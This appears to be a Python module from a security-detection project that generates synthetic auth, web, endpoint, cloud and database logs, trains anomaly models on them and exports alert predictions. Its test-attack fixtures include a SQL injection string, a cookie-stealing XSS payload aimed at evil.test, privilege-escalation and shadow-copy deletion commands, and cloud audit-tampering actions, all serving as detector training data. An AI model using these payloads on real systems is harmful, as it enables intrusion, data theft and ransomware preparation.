"""Generate 5 structured CSV datasets, train AI models from them, and export alert predictions with reasoning."""

from __future__ import annotations

import csv
import random
from pathlib import Path

from .correlator import CorrelationEngine
from .data_generator import generate_training_data
from .features import (
    extract_auth_features,
    extract_cloud_features,
    extract_database_features,
    extract_text_payload,
)
from .models import MultiSourceDetector
from .schema import LOG_SOURCES, NormalizedLog, ScoredLog, normalize_raw_log

BASE_DIR = Path(__file__).resolve().parent.parent
STRUCTURED_DIR = BASE_DIR / "structured_datasets"
RESULTS_DIR = BASE_DIR / "prediction_results"


def _make_test_attack_logs(seed: int = 99) -> dict[str, list[NormalizedLog]]:
    """Create unseen test attack logs (plus attack chains) for all 5 sources."""
    rng = random.Random(seed)
    attacks: dict[str, list[NormalizedLog]] = {src: [] for src in LOG_SOURCES}

    # Auth test attacks (brute force, foreign takeover, MFA fatigue)
    auth_cases = [
        ("2026-12-28T02:14:01Z", "rohan.sharma", "185.220.101.45", "Moscow, RU", "login_failed", "failed", "Invalid password (attempt 4 of 4 in 20 seconds)"),
        ("2026-12-28T02:14:28Z", "rohan.sharma", "185.220.101.45", "Moscow, RU", "login_success", "success", "Successful login after multiple failures from unusual country"),
        ("2026-12-28T03:05:10Z", "dev.intern", "45.133.1.99", "Kyiv, UA", "login_failed", "failed", "Invalid password (attempt 6 of 6 in 15 seconds)"),
        ("2026-12-28T01:40:00Z", "ananya.iyer", "91.240.118.12", "Sofia, BG", "mfa_fatigue", "failed", "MFA prompt abuse (12 push attempts in 60 seconds) from unusual country"),
    ]
    for _ in range(15):
        ts, usr, ip, loc, ev, st, det = rng.choice(auth_cases)
        attacks["auth_logs"].append(normalize_raw_log({
            "timestamp": ts, "source": "auth_logs", "user": usr, "ip": ip,
            "location": loc, "event": ev, "status": st, "details": det,
        }))

    # Web test attacks (scans, SQLi, XSS, path traversal)
    web_cases = [
        ("2026-12-28T02:10:04Z", "anonymous", "185.220.101.45", "Moscow, RU", "http_scan", "404_not_found", "Rapidly requested /admin, /wp-login, /api/config (45 requests in 10s)"),
        ("2026-12-28T02:27:10Z", "anonymous", "45.133.1.99", "Kyiv, UA", "http_scan", "404_not_found", "GET /.env -> HTTP 404 (30 requests in 8s)"),
        ("2026-12-28T04:12:00Z", "anonymous", "185.220.101.45", "Moscow, RU", "sqli_attempt", "403_forbidden", "GET /search?q=' OR 1=1-- UNION SELECT username,password FROM users"),
        ("2026-12-28T04:15:00Z", "anonymous", "91.240.118.12", "Sofia, BG", "xss_attempt", "400_bad_request", "POST /comments body=<script>fetch('https://evil.test/?c='+document.cookie)</script>"),
    ]
    for _ in range(15):
        ts, usr, ip, loc, ev, st, det = rng.choice(web_cases)
        attacks["web_logs"].append(normalize_raw_log({
            "timestamp": ts, "source": "web_logs", "user": usr, "ip": ip,
            "location": loc, "event": ev, "status": st, "details": det,
        }))

    # Endpoint test attacks (privilege escalation, lateral movement, persistence, ransomware)
    ep_cases = [
        ("2026-12-28T02:18:15Z", "rohan.sharma", "WKSTN-042", "process_execution", "warning", "Executed: powershell.exe -enc net localgroup Administrators rohan.sharma /add"),
        ("2026-12-28T02:19:40Z", "rohan.sharma", "WKSTN-042", "lateral_movement", "warning", "Executed: psexec.exe \\\\PROD-DB-01 -u rohan.sharma cmd.exe /c whoami"),
        ("2026-12-28T03:20:00Z", "vikram.nair", "WKSTN-024", "process_execution", "critical", "Executed: cmd.exe /c vssadmin delete shadows /all /quiet"),
        ("2026-12-28T03:22:00Z", "vikram.nair", "WKSTN-024", "lateral_movement", "warning", "Executed: powershell.exe Invoke-Command -ComputerName SRV-APP-02 -ScriptBlock {hostname}"),
    ]
    for _ in range(15):
        ts, usr, host, ev, st, det = rng.choice(ep_cases)
        attacks["endpoint_logs"].append(normalize_raw_log({
            "timestamp": ts, "source": "endpoint_logs", "user": usr, "host": host,
            "event": ev, "status": st, "details": det,
        }))

    # Cloud test attacks (S3 bucket public exposure, rogue IAM admin, disabled CloudTrail)
    cloud_cases = [
        ("2026-12-28T02:21:09Z", "rohan.sharma", "185.220.101.45", "Moscow, RU", "s3_policy_change", "critical", "Changed bucket 'company-customer-backups' access from PRIVATE to PUBLIC"),
        ("2026-12-28T03:30:00Z", "vikram.nair", "91.240.118.12", "Sofia, BG", "iam_create_admin", "critical", "Attached AdministratorAccess policy to rogue IAM user backdoor_admin"),
        ("2026-12-28T03:35:00Z", "rohan.sharma", "185.220.101.45", "Moscow, RU", "stop_logging", "critical", "Executed cloudtrail:StopLogging to disable audit trail"),
    ]
    for _ in range(15):
        ts, usr, ip, loc, ev, st, det = rng.choice(cloud_cases)
        attacks["cloud_logs"].append(normalize_raw_log({
            "timestamp": ts, "source": "cloud_logs", "user": usr, "ip": ip,
            "location": loc, "event": ev, "status": st, "details": det,
        }))

    # Database test attacks (bulk PII export, payroll dump)
    db_cases = [
        ("2026-12-28T02:25:33Z", "rohan.sharma", "PROD-DB-01", "bulk_export", "critical", "Query 'SELECT * FROM customers_pii' exported 50,000 rows (450 MB)"),
        ("2026-12-28T03:45:00Z", "vikram.nair", "PROD-DB-01", "bulk_export", "critical", "Query 'SELECT * FROM employee_payroll' exported 18,500 rows (120 MB)"),
        ("2026-12-28T03:50:00Z", "dev.intern", "PROD-DB-01", "dump", "critical", "Query 'SELECT * FROM secrets_credentials' exported 12,000 rows (85 MB)"),
    ]
    for _ in range(15):
        ts, usr, host, ev, st, det = rng.choice(db_cases)
        attacks["database_logs"].append(normalize_raw_log({
            "timestamp": ts, "source": "database_logs", "user": usr, "host": host,
            "event": ev, "status": st, "details": det,
        }))

    return attacks


def _row_for_csv(log: NormalizedLog, split: str, label_str: str) -> dict[str, object]:
    """Flatten a NormalizedLog + extracted structured features into a CSV-friendly dict."""
    base: dict[str, object] = {
        "split": split,
        "timestamp": log.timestamp.isoformat().replace("+00:00", "Z"),
        "source": log.source,
        "user": log.user or "",
        "ip": log.ip or "",
        "host": log.host or "",
        "location": log.location,
        "event": log.event,
        "status": log.status,
        "details": log.details,
    }
    if log.source == "auth_logs":
        f = extract_auth_features(log)
        base.update({
            "login_hour_utc": int(f[0]),
            "off_hours_flag": int(f[1]),
            "foreign_location_flag": int(f[2]),
            "failed_login_flag": int(f[3]),
            "failed_attempt_count": int(f[4]),
            "success_after_failures": int(f[5]),
            "suspicious_auth_context": int(f[6]),
        })
    elif log.source == "cloud_logs":
        f = extract_cloud_features(log)
        base.update({
            "off_hours_flag": int(f[0]),
            "foreign_location_flag": int(f[1]),
            "policy_or_iam_change": int(f[2]),
            "bucket_made_public": int(f[3]),
            "logging_tamper_flag": int(f[4]),
            "status_severity_level": int(f[5]),
        })
    elif log.source == "database_logs":
        f = extract_database_features(log)
        base.update({
            "off_hours_flag": int(f[0]),
            "rows_returned": int(f[1]),
            "export_volume_mb": round(float(f[2]), 3),
            "select_star_flag": int(f[3]),
            "sensitive_table_flag": int(f[4]),
            "bulk_export_flag": int(f[5]),
            "status_severity_level": int(f[6]),
        })
    elif log.source in ("web_logs", "endpoint_logs"):
        det_l = log.details.lower()
        base.update({
            "off_hours_flag": 1 if (log.timestamp.hour < 6 or log.timestamp.hour >= 19) else 0,
            "is_error_status": 1 if any(t in log.status.lower() for t in ("404", "403", "400", "500", "warning", "critical")) else 0,
            "text_payload": extract_text_payload(log),
        })
    base["label"] = label_str
    return base


def build_structured_datasets(output_dir: Path = STRUCTURED_DIR) -> dict[str, Path]:
    """Generate 5 Orange-ready structured CSV datasets (one per log source) with train/test splits."""
    output_dir.mkdir(parents=True, exist_ok=True)
    raw_train = generate_training_data(seed=42)
    normal_eval = generate_training_data(seed=101)
    attack_eval = _make_test_attack_logs(seed=99)

    written: dict[str, Path] = {}
    for source in LOG_SOURCES:
        rows: list[dict[str, object]] = []
        train_logs, train_labels = raw_train[source]
        for log, lbl in zip(train_logs, train_labels):
            rows.append(_row_for_csv(log, split="train", label_str="attack" if lbl == 1 else "normal"))

        # Add held-out normal rows (30 per source) + test attack rows (15 per source)
        eval_logs, eval_labels = normal_eval[source]
        normal_slice = [lg for lg, lb in zip(eval_logs, eval_labels) if lb == 0][:30]
        for log in normal_slice:
            rows.append(_row_for_csv(log, split="test", label_str="normal"))
        for log in attack_eval[source]:
            rows.append(_row_for_csv(log, split="test", label_str="attack"))

        out_path = output_dir / f"{source}_structured.csv"
        fieldnames = list(rows[0].keys())
        with out_path.open("w", newline="", encoding="utf-8") as fh:
            writer = csv.DictWriter(fh, fieldnames=fieldnames)
            writer.writeheader()
            writer.writerows(rows)
        written[source] = out_path

    return written


def load_structured_csvs(
    input_dir: Path = STRUCTURED_DIR,
) -> tuple[dict[str, tuple[list[NormalizedLog], list[int]]], list[tuple[NormalizedLog, int]]]:
    """Load the 5 structured CSV files into (train_dataset, test_rows)."""
    train_dataset: dict[str, tuple[list[NormalizedLog], list[int]]] = {src: ([], []) for src in LOG_SOURCES}
    test_rows: list[tuple[NormalizedLog, int]] = []

    for source in LOG_SOURCES:
        csv_path = input_dir / f"{source}_structured.csv"
        with csv_path.open("r", newline="", encoding="utf-8") as fh:
            reader = csv.DictReader(fh)
            for row in reader:
                norm = normalize_raw_log({
                    "timestamp": row["timestamp"],
                    "source": row["source"],
                    "user": row["user"] or None,
                    "ip": row["ip"] or None,
                    "host": row["host"] or None,
                    "location": row["location"] or "Unknown",
                    "event": row["event"],
                    "status": row["status"],
                    "details": row["details"],
                })
                label_int = 1 if row["label"].strip().lower() == "attack" else 0
                if row["split"].strip().lower() == "train":
                    train_dataset[source][0].append(norm)
                    train_dataset[source][1].append(label_int)
                else:
                    test_rows.append((norm, label_int))

    return train_dataset, test_rows


def _write_prediction_csv(path: Path, rows: list[dict[str, object]]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    fieldnames = [
        "timestamp",
        "source",
        "user",
        "ip",
        "host",
        "location",
        "event",
        "status",
        "details",
        "actual_label",
        "predicted_alert",
        "anomaly_score",
        "model_used",
        "reasoning",
        "top_ai_factors",
    ]
    with path.open("w", newline="", encoding="utf-8") as fh:
        writer = csv.DictWriter(fh, fieldnames=fieldnames)
        writer.writeheader()
        writer.writerows(rows)


def run_structured_train_and_predict(
    structured_dir: Path = STRUCTURED_DIR,
    results_dir: Path = RESULTS_DIR,
) -> dict[str, object]:
    """Build 5 structured CSVs, train models on them, predict on test logs, and write result CSVs."""
    dataset_files = build_structured_datasets(structured_dir)
    train_dataset, test_rows = load_structured_csvs(structured_dir)

    detector = MultiSourceDetector()
    trained_counts = detector.train_from_dataset(train_dataset)

    correlator = CorrelationEngine(window_minutes=30, min_sources=2)
    all_rows: list[dict[str, object]] = []
    alert_rows: list[dict[str, object]] = []
    non_alert_rows: list[dict[str, object]] = []
    scored_test: list[ScoredLog] = []

    tp = fp = tn = fn = 0
    for log, actual_int in test_rows:
        scored = detector.score_log(log)
        scored_test.append(scored)
        pred_int = 1 if scored.is_anomalous else 0
        if actual_int == 1 and pred_int == 1:
            tp += 1
        elif actual_int == 0 and pred_int == 1:
            fp += 1
        elif actual_int == 0 and pred_int == 0:
            tn += 1
        else:
            fn += 1

        factors_str = "; ".join(f"{f.factor}={f.value}" for f in scored.explanation_factors)
        row_out = {
            "timestamp": log.timestamp.isoformat().replace("+00:00", "Z"),
            "source": log.source,
            "user": log.user or "",
            "ip": log.ip or "",
            "host": log.host or "",
            "location": log.location,
            "event": log.event,
            "status": log.status,
            "details": log.details,
            "actual_label": "attack" if actual_int == 1 else "normal",
            "predicted_alert": "ALERT" if scored.is_anomalous else "NON_ALERT",
            "anomaly_score": scored.anomaly_score,
            "model_used": scored.model_name,
            "reasoning": scored.reason,
            "top_ai_factors": factors_str or "within_normal_baseline",
        }
        all_rows.append(row_out)
        if scored.is_anomalous:
            alert_rows.append(row_out)
        else:
            non_alert_rows.append(row_out)

    results_dir.mkdir(parents=True, exist_ok=True)
    _write_prediction_csv(results_dir / "predictions_all.csv", all_rows)
    _write_prediction_csv(results_dir / "alerts_predicted.csv", alert_rows)
    _write_prediction_csv(results_dir / "non_alerts_predicted.csv", non_alert_rows)

    incidents_by_id: dict[str, object] = {}
    for scored in sorted(scored_test, key=lambda item: item.log.timestamp):
        for inc in correlator.add_event(scored):
            incidents_by_id[inc.id] = inc
    incidents = sorted(incidents_by_id.values(), key=lambda inc: inc.risk_score, reverse=True)
    inc_path = results_dir / "correlated_incidents.csv"
    with inc_path.open("w", newline="", encoding="utf-8") as fh:
        inc_fields = [
            "incident_id", "title", "risk_score", "severity",
            "users", "ips", "hosts", "sources_hit", "detected_tactics", "summary", "recommendations",
        ]
        writer = csv.DictWriter(fh, fieldnames=inc_fields)
        writer.writeheader()
        for inc in incidents:
            writer.writerow({
                "incident_id": inc.id,
                "title": inc.title,
                "risk_score": inc.risk_score,
                "severity": inc.severity,
                "users": ", ".join(inc.users),
                "ips": ", ".join(inc.ips),
                "hosts": ", ".join(inc.hosts),
                "sources_hit": ", ".join(inc.sources_hit),
                "detected_tactics": ", ".join(inc.detected_tactics),
                "summary": inc.summary,
                "recommendations": " | ".join(inc.recommendations),
            })

    total = len(test_rows)
    accuracy = round((tp + tn) / total, 4) if total else 0.0
    precision = round(tp / (tp + fp), 4) if (tp + fp) else 0.0
    recall = round(tp / (tp + fn), 4) if (tp + fn) else 0.0

    return {
        "structured_files": {k: str(v) for k, v in dataset_files.items()},
        "trained_counts": trained_counts,
        "test_total": total,
        "alerts_predicted": len(alert_rows),
        "non_alerts_predicted": len(non_alert_rows),
        "confusion_matrix": {"tp": tp, "fp": fp, "tn": tn, "fn": fn},
        "accuracy": accuracy,
        "precision": precision,
        "recall": recall,
        "incidents_correlated": len(incidents),
        "results_dir": str(results_dir),
    }


if __name__ == "__main__":
    report = run_structured_train_and_predict()
    print("Structured CSVs created:", report["structured_files"])
    print("Trained counts:", report["trained_counts"])
    print("Test summary:", {k: report[k] for k in ("test_total", "alerts_predicted", "non_alerts_predicted", "confusion_matrix", "accuracy", "precision", "recall", "incidents_correlated")})
    print("Results saved to:", report["results_dir"])
